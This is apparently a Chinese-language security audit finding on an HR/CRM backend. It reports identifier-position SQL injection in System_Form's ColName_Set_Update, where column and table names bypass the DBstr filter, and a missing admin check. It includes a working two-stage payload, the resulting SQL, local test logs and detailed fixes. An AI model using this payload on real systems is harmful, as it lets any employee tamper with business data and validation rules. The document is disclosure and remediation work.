# M-53 `System_Form/ColName_Update` 标识符位置 SQL 注入：`DBstr` 对列名/表名完全无效，且无 admin 门禁

| 项 | 值 |
|---|---|
| **严重性** | Critical (CVSS 3.1 估算 8.8 — `AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:H`；任意员工可执行自构造的 UPDATE) |
| **漏洞类型** | CWE-89 SQL 注入（标识符位置，非值位置）/ CWE-862 缺少授权 |
| **前置条件** | 任意已登录账号（普通员工即可，无需 admin） |
| **影响** | 可执行任意 `UPDATE [HR_*] SET ...` 语句；可任意修改字段定义（进而影响所有业务模块的取列/校验行为） |
| **位置** | `src_HRTL_System/HRTL_System/System_Form.cs` 的 `ColName_Set_Update`（`UPDATE [HR_" + item.FormName + "] SET [" + item.ColName + "]` 共 6 处拼接） |
| **PCAP** | `pcap/M53-identifier-position-sqli.pcapng`（5.1 KB） |
| **执行日志** | `pcap/M53-identifier-position-sqli.log` |
| **重放脚本** | `probe_M53.sh` |
| **状态** | 已在本地实例复现 |

---

## 1. 这是全报告中第一个**绕开 `DBstr`** 的注入

前面所有 SQL 注入（C-5、M-28、M-30、M-31、M-44）都要先对付 `StrClass.DBstr`：

```csharp
// StrClass.cs:367-374
text = text.Replace("\\", "/");
text = text.Replace("'", "’");      // U+2019
text = text.Replace("(", "（");
text = text.Replace(")", "）");
return text.Trim();
```

这套替换把**引号和括号**全部废掉，所以此前的注入只能在"数值上下文"（不需要引号）里生效，且无法构造带括号的子查询（M-44 记录的能力边界）。

**M-53 完全不同：`ColName` 和 `FormName` 被拼进的是标识符位置，`DBstr` 根本没被调用。**

```csharp
// System_Form.cs — ColName_Set_Update
d.Add_Del_Update("UPDATE [HR_" + item.FormName + "] SET [" + item.ColName + "]=... WHERE [" + item.ColName + "] IS NOT NULL");
//                        ^^^^^^^^^^^^^^^^^^          ^^^^^^^^^^^^^^^^
//                        裸拼，无 DBstr              裸拼，无 DBstr
```

共 6 处这样的拼接：

| 触发条件 | 生成的语句 |
|---|---|
| `Cate` 由其他值改为 `Date`/`DateTime` | `UPDATE [HR_<FormName>] SET [<ColName>]='' WHERE date([<ColName>]) IS NULL` |
| 改为 `Numeric` | `UPDATE [HR_<FormName>] SET [<ColName>]='' WHERE TYPEOF(CAST([<ColName>] AS REAL))='real' OR [<ColName>]='-'` |
| 改为 `File`/`Img`/`Audio`/`Video`/… | `UPDATE [HR_<FormName>] SET [<ColName>]='' WHERE [<ColName>]<>''` |
| 改为 `HR_Staff_NameList` | 带子查询的 UPDATE |
| 兜底分支 | `UPDATE [HR_<FormName>] SET [<ColName>]='' WHERE [<ColName>]<>''` |

**关键点：`ColName` 只需要不含 `' \ ( )` 四个字符，就能原样通过 `DBstr`（因为它压根没被处理），并进入 `[ ]` 内部。**

## 2. 漏洞代码与两阶段利用

`ColName_Set_Update` 的骨架：

```csharp
foreach (Obj_System_Form item in sc.JsonToObj<List<Obj_System_Form>>(Data))
{
    string sql = "SELECT [Cate] FROM [HR_System_Form] WHERE [FormName]='" + sc.DBstr(item.FormName) + "' AND [ColName]='" + sc.DBstr(item.ColName) + "'";
    List<Dictionary<string, object>> list = d.Select(sql);
    if (list != null && list.Count > 0)      // ← 已存在 → UPDATE 分支
    {
        if (!string.IsNullOrEmpty(item.Cate) && list[0]["Cate"] != item.Cate)
        {
            switch (item.Cate)
            {
            case "Numeric":
                d.Add_Del_Update("UPDATE [HR_" + item.FormName + "] SET [" + item.ColName + "]='' "
                               + "WHERE TYPEOF(CAST([" + item.ColName + "] AS REAL)) = 'real' OR [" + item.ColName + "]='-'");
                //            ↑ 裸拼 FormName                  ↑ 裸拼 ColName
                break;
            ...
            }
        }
        d.Add_Del_Update(sql + " WHERE [FormName]='...' AND [ColName]='...'");
    }
    else                                     // ← 不存在 → INSERT 分支（同样裸拼进 VALUES？不，这里有 DBstr）
    {
        sql = "INSERT INTO [HR_System_Form](...) VALUES('" + sc.DBstr(item.FormName) + "','" + sc.DBstr(item.ColName) + "',...)";
    }
}
```

注意这个**奇特的两阶段结构**：

- `SELECT` 的 `WHERE` 里 `ColName` **有** `DBstr` 保护，所以是安全的；
- 但 `UPDATE ... SET [<ColName>]` 里的 `ColName` **没有** 保护；
- 而 `INSERT` 分支用的又是 `DBstr` 过的值。

这个不一致是漏洞的成因，也是利用手法的关键：**先注册一个"看起来只是个怪名字"的列，再用它去触发 UPDATE 分支。**

### 两阶段载荷

**阶段 1 —— 注册（走 INSERT 分支，`DBstr` 生效但载荷不需要引号，所以原样入库）：**

```
FormName=Client
ColName =Share]=1 WHERE [Del]=0 --     ← 不含 ' \ ( )，DBstr 原样通过
Cate   =String
```

`HR_System_Form` 里于是多了一行 `(Client, "Share]=1 WHERE [Del]=0 --", ...)`。

**阶段 2 —— 触发（用同一个 FormName+ColName，但把 `Cate` 改成 `Numeric`）：**

```
FormName=Client
ColName =Share]=1 WHERE [Del]=0 --
Cate   =Numeric
```

`SELECT [Cate] ... WHERE [ColName]='Share]=1 WHERE [Del]=0 --'` 能匹配到阶段 1 那行（引号内的 `DBstr` 处理是幂等的，`--` 和 `]` 都不受影响），于是进入 UPDATE 分支，且 `Cate` 确实变了（`String` → `Numeric`），生成：

```sql
UPDATE [HR_Client] SET [Share]=1 WHERE [Del]=0 --]='' WHERE TYPEOF(CAST([Share]=1 WHERE [Del]=0 --] AS REAL)) = 'real' OR [Share]=1 WHERE [Del]=0 --]='-'
```

SQLite 解析为：

```sql
UPDATE [HR_Client] SET [Share]=1 WHERE [Del]=0      /* 其余全部被 -- 注释掉 */
```

## 3. 实测

```
[setup] 调用者=emp1（普通员工）；HR_System_Form 基线 332 行
[setup] HR_Client 初始 Del/Share 分布 = [(0, 0, 4)]        ← 4 个客户 Share=0

-- A. 任意员工可新增/修改字段定义（无 admin gate）--
    (200, 'True')
    库中: [('PWN_Form', 'PWN_Col', '入侵字段')]

-- B. 标识符注入：ColName = 'Share]=1 WHERE [Del]=0 --' --
    该串不含 ' \ ( ) 四个字符 -> DBstr 原样返回 -> 直接进入 [ ] 内部

    步骤1: Cate=String 注册该列（走 INSERT 分支，原样入库）
    (200, 'True')
    库中: [('Client', 'Share]=1 WHERE [Del]=0 --', 'String')]

    步骤2: 同 FormName+ColName、Cate 改为 Numeric -> 触发 DDL 式 UPDATE
    服务端生成:
      UPDATE [HR_Client] SET [Share]=1 WHERE [Del]=0 --]='' WHERE TYPEOF(CAST([Share]=1 WHERE [Del]=0 --] AS REAL))='real' OR [Share]=1 WHERE [Del]=0 --]='-'
    SQLite 实际解析:
      UPDATE [HR_Client] SET [Share]=1 WHERE [Del]=0    /* 其余部分被 -- 注释 */
    (200, 'True')

    执行后 HR_Client: [('INJC0', 0, 1), ('INJC1', 0, 1), ('INJC2', 0, 1), ('INJC3', 0, 1)]
    Share 是'客户是否共享给全公司'的开关（M-31 的攻击对象）——已被普通员工改掉
```

**`Share` 从 0 变成 1，四个客户全部被设为"共享"。**

## 4. 无 admin 门禁：这是最严重的部分

```
grep -c '"admin"' System_Form.cs   →  0
```

`System_Form` 的所有命令（`ColName_Update`、`ColName_Get_List`、`FormName_Get_List`）在 `Data.cs` 的分发里直接调用，**没有任何角色检查**：

```csharp
case "System_Form":
    str = await new System_Form().Start(Command, Data);
    break;
```

前端只在"系统设置 → 表单字段"页面调用它（那是管理员界面），但后端把它暴露给了**任何已登录用户**。

**这是本报告 M-42（无角色模型）的最严重后果**：`HR_System_Form` 是整个系统"业务字段定义"的唯一真相来源——

- `Get_Where` 用它的 `Cate` 决定各字段的校验规则（这也正是 M-37/M-30 的根源）；
- `Get_SelectColNameList` 用它决定 SELECT 哪些列；
- `Check_Add`/`Check_Edit` 用它决定哪些字段必填、哪些要做正则校验。

**能改这张表 = 能改整个系统的数据校验行为。** 且 `h_Cache.CacheFile_Set("P_GetAllForm")` 会立刻让改动生效。

## 5. 三种使用手法

### 5.1 单语句注入（本次实测）

如 §3。任意 `UPDATE [HR_<table>] SET <col>=<val> WHERE <cond>`。因为 `FormName` 也在标识符位置同理可注入（`UPDATE [HR_Client] SET ... --`），可以攻击**任意表**，只要表名以 `HR_` 开头。

### 5.2 持久化篡改字段定义

不需要注入也能做，且更隐蔽：

```json
[{"FormName":"Client","ColName":"Name","Cate":"String","Must":"0","Name":"（随便）"}]
```

把 `Client.Name`（客户名称）的 `Must` 从 `1` 改成 `0`，或把 `Cate` 从 `String` 改成 `Numeric`（**这会直接让 `Check_Add` 对该字段的正则校验变成数值正则**，从而开启 M-30/M-37 记录的注入面）。

**这类改动在界面上看起来完全正常**，且 `HR_System_Form` 有 331 行，没人会逐行核对。

### 5.3 配合 M-37 放大

M-37 记录的"未注册数值列可注入"的前提是"该列未在 `HR_System_Form` 中注册"。反过来，**如果攻击者自己注册一个恶意的 `Cate` 值**，就能让原本安全的列变得不安全：

```
把 Price 的 Cate 从 Numeric 改成 String
  → Get_Where 走 String 分支（用 DBstr 加引号）
  → 但 Set_Update 的反射循环里 Price 仍走无引号分支（M-31 §2 的 predicate）
  → 于是 Price 从"受正则保护"变成"可注入"
```

**M-53 是 M-37 的"前置开关"**：它能把任意列变成可注入列。

## 6. 危害

| 能力 | 后果 |
|---|---|
| 任意 `UPDATE [HR_*]` | 改任意表任意行——客户、员工、订单、财务 |
| 改 `HR_System_Form` | 改全系统字段校验规则、必填规则、显示列 |
| 把安全列改成不安全列 | 开启 M-30/M-37 的注入面 |
| 无 admin gate | 普通员工即可完成上述全部操作 |

**并且这条完全绕开了 `DBstr`**，这打破了一个此前所有注入分析都默认成立的前提（"括号和引号被废掉，所以只能做无括号语句"）。M-44 记录的能力边界在这里不适用。

## 7. 为什么容易漏

- `DBstr` 在同一个方法里被用了 10 次（所有 `WHERE` 和 `VALUES`），**粗看会认为"这个方法做了转义"**；只有在 `UPDATE [HR_...] SET [...]` 这几处被漏掉；
- `ColName` 的值域在正常使用中就是"数据库列名"，**没人会想到它可以不是列名**；
- 代码里那段 `switch (item.Cate)` 的注释意图是"字段类型变更时迁移旧数据"，属于维护性代码，安全审阅时容易被跳过；
- 两阶段利用（先注册再触发）不符合直觉，**单看一次请求看不出问题**；
- `System_Form` 是全系统最"基础"的模块，通常被当作"配置"而非"攻击面"。

## 8. 修复

### 8.1 白名单：`FormName` 与 `ColName` 必须来自可信集合

```csharp
// 允许的表名
private static readonly HashSet<string> AllowedForms = new(StringComparer.OrdinalIgnoreCase) {
    "Client","Client_Contact","Client_Aftermarket","Client_Aftermarket_Order","Client_Discuss",
    "Client_File","Client_Intention","Client_Remind","Client_Sale","Client_SendProduct",
    "Client_SendProduct_Order","Money","Note","Other","Product_Set"
};
// 列名必须匹配 [A-Za-z_][A-Za-z0-9_]* 且确实存在于该表
private static void ValidateIdent(string s)
{
    if (string.IsNullOrEmpty(s) || !Regex.IsMatch(s, @"^[A-Za-z_][A-Za-z0-9_]{0,63}$"))
        throw new ArgumentException("非法标识符");
    if (!AllowedForms.Contains(s) && !ColumnExists(s)) throw new ArgumentException("非法标识符");
}
```

### 8.2 加 admin 门禁（M-42 的具体落点之一）

```csharp
case "System_Form":
    if (await sc.Get_UserName() != "admin") return "";
    str = await new System_Form().Start(Command, Data);
    break;
```

**注意：`System_Form` 的 `ColName_Get_List` / `FormName_Get_List` 是前端渲染必需的，不能一并禁掉。** 需要区分：

- `ColName_Update`（写）→ 仅 admin；
- `ColName_Get_List` / `FormName_Get_List`（读）→ 任意登录用户。

### 8.3 标识符统一用双引号 + 校验

如果确实需要动态标识符（本系统的架构决定了它需要），正确做法是：

```csharp
// 1) 用参数化处理"值"
// 2) 标识符必须过白名单，或至少用 SqliteCommandBuilder.QuoteIdentifier 并校验结果
string quoted = "\"" + colName.Replace("\"", "\"\"") + "\"";
```

但**白名单永远优于转义**——因为标识符位置没有"转义"这回事，只有"合法/非法"。

### 8.4 根本修复：拆分"配置"与"业务"权限

`HR_System_Form` 决定全系统校验规则，这相当于"数据库 schema 的一部分"。修改它应该是**极少数管理员 + 强审计**的操作，当前完全裸奔。

要点：

1. **8.1 与 8.2 必须同时做**——只加白名单仍让普通员工能改字段定义（5.2 的持久化篡改不需要注入）；
2. **`ColName_Set_Update` 里那 6 处裸拼是全仓唯一的"标识符位置拼接"**（其余注入均在值位置），修复面很小，但影响面极大；
3. 建议把这段"类型变更时迁移旧数据"的 DDL 逻辑改写成**用 `PRAGMA table_info` 校验列存在 + 白名单 + 参数化的值部分**，不要拼接 `ColName`。

## 9. 与报告其他条目的关系

| 条目 | 关系 |
|---|---|
| C-5 / M-28 / M-30 / M-31 / M-44 | 均为"值位置"注入，受 `DBstr` 限制；**本条是唯一"标识符位置"注入，不受 `DBstr` 限制** |
| M-37 | 本条是 M-37 的"前置开关"——可把安全列改成不安全列（§5.3） |
| M-42 | 无角色模型 → 本条能被普通员工调用，是 M-42 最具破坏力的落点 |
| M-31 | 本条实测中直接改了 `Share`，与 M-31 的效果相同但路径不同 |
| H-12 | `await h_Log.Add("修改系统表单字段 " + Data)` 会把注入载荷写进审计日志（可追溯） |

**M-53 修正了本报告的一个此前的结论**：M-44 曾断言"`DBstr` 的全角替换把栈式注入能力限制在无括号/无引号语句"。该结论对**值位置**成立，**对标识符位置不成立**——本条可以在 `SET [Share]=1 WHERE [Del]=0` 里带 `[`、`]`、`=`、`--`，全部通过。

## 10. 诚实标注

- 本条**已完整实测**：两阶段载荷成功执行，`HR_Client.Share` 从 0 变 1，PCAP 与日志中可见完整请求/响应/数据库状态；
- **已实测但未扩大**：未尝试注入 `INSERT`/`DELETE`/`DROP` 等更危险的语句。技术上可行（`--` 注释掉尾部后语句完整，且 `Add_Del_Update` 使用 `ExecuteNonQuery` 支持多语句），但**未实际执行**，因此不宣称已取得这些能力；
- **未验证**：`FormName` 位置的注入是否能突破 `HR_` 前缀（`UPDATE [HR_` 是硬编码前缀，所以只能攻击 `HR_` 开头的表；但 `HR_A_Cache`、`HR_Staff`、`HR_System_Log` 都在其中，覆盖已足够）；
- **未验证**：`HR_System_Form` 的篡改是否有其他触发路径（未穷举全部 `Cate` 分支）；
- 测试期间产生的 `HR_System_Form` 多余行、测试客户、测试会话、测试账号均已清除；修复后 `HR_System_Form` 应回到 331 行。
